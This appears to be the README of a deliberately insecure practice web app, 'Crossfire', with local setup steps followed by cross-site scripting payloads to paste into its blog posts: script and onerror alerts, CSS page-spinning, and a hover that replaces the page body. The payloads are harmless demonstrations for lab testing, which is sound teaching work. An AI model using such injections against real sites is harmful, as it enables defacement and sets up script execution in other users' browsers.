# Crossfire
Intentionally insecure, for your inconvenience.

---

# Running the app

1. Extract files from the .zip to a directory of your choice.

2. Open PowerShell and `cd` into the project folder.

3. Create a virtual environment and activate it:

```powershell
# create venv named .venv
py -m venv .venv
# activate
.\.venv\Scripts\Activate.ps1
```

4. Install Python dependencies:

```powershell
python -m pip install -r requirements.txt
```

5. Create a `.env` file next to `app.py` and add a `SECRET_KEY` (single line):

```text
SECRET_KEY=your_generated_secret_here
```

6. Start the app:

```powershell
python app.py
```

7. Open your browser to: `http://127.0.0.1:5000`.

---

# Example XSS commands for testing
Copy and paste these in your blog post to test them.


1. The Classic Pop-up

Uses a <script> tag to execute JavaScript that creates a simple alert box.

Payload:
```html
<script>alert('This blog has been HACKED!');</script>
```

2. Image & Event Handler

These payloads use HTML tags like <img> and their event handlers to execute code.

The Rickroll Image - A simple HTML injection that embeds an animated GIF.

```html
<img src="https://i.giphy.com/media/v1.Y2lkPTc5MGI3NjExbDB1M2FiaWNzOG9wNThjN2Nudnd0aXRucmE3ejdnZWVrYXZtY2FkYiZlcD12MV9pbnRlcm5hbF9naWZfYnlfaWQmY3Q9Zw/lgcUUCXgC8mEo/giphy.gif" alt="Never Gonna Give You Up" width="500">
```

The Broken Image Alert - A more common XSS vector that uses the `onerror` event handler of an image tag.

```html
<img src="x" onerror="alert('Oops, the image is broken... and so is this website\'s security!');">
```

3. CSS & Style 

Injecting a <style> tag can alter the appearance of the entire page, demonstrating control over the Document Object Model (DOM).

Make Everything Spin - This CSS payload makes the entire page rotate endlessly.

```html
<style>
  body {
    animation: spin 2s linear infinite;
  }
  @keyframes spin {
    100% {
      transform: rotate(360deg);
    }
  }
</style>
<h2>If you're reading this, I hope you're not dizzy!</h2>
```

4. Interactive Mouse examples

These examples use mouse events like `onmouseover` to trigger actions when a user interacts with an element.

The Surprise Message - Creates an alert when a user hovers their mouse over a link.

```html
<a href="#" onmouseover="alert('I lied!');">Hover over me for free money!</a>
```

The Page Takeover - Replaces the entire page's content when a user hovers over a heading.

```html
<h1 onmouseover="document.body.innerHTML = '<h1>This page has been taken over!</h1>';">
    Hover here!
</h1>
```
